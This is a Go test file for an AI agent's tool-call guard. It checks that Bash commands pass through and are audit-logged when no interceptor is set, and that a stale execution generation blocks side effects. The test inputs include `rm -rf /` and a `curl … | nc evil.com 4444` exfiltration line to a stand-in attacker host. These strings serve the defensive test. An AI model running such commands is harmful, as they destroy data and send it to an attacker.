package guard

import (
	"context"
	"encoding/json"
	"errors"
	"testing"

	"github.com/Autumn-27/baize/intercept"
	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

// TestPreToolUseGenerationGate verifies the P0 execution-generation gate: a work
// whose generation validator returns non-nil (the task was paused since it
// claimed the intent) is rejected at the very top of PreToolUse — before any
// intercept-rule evaluation or approval, so a stale worker cannot push a new
// side effect after a pause/resume cycle.
func TestPreToolUseGenerationGate(t *testing.T) {
	g := New()
	input, _ := json.Marshal(map[string]string{"command": "echo hi"})

	// 代次仍有效 → 放行（任务未暂停，快照 == 当前）
	okCtx := intercept.WithGenerationCheck(context.Background(), func() error { return nil })
	if blocked, _, _ := g.Hooks().PreToolUse(okCtx, "Bash", input); blocked {
		t.Error("valid generation should pass")
	}

	// 代次过期 → 拒绝（任务暂停过，旧 Worker 快照落后）
	staleErr := errors.New("任务执行代次已推进")
	staleCtx := intercept.WithGenerationCheck(context.Background(), func() error { return staleErr })
	blocked, _, _ := g.Hooks().PreToolUse(staleCtx, "Bash", input)
	if !blocked {
		t.Error("stale generation should block the side effect")
	}

	// 无代次回调（普通聊天/测试上下文）→ 放行，保持旧行为
	if blocked, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input); blocked {
		t.Error("no generation gate should pass (legacy behavior)")
	}
}
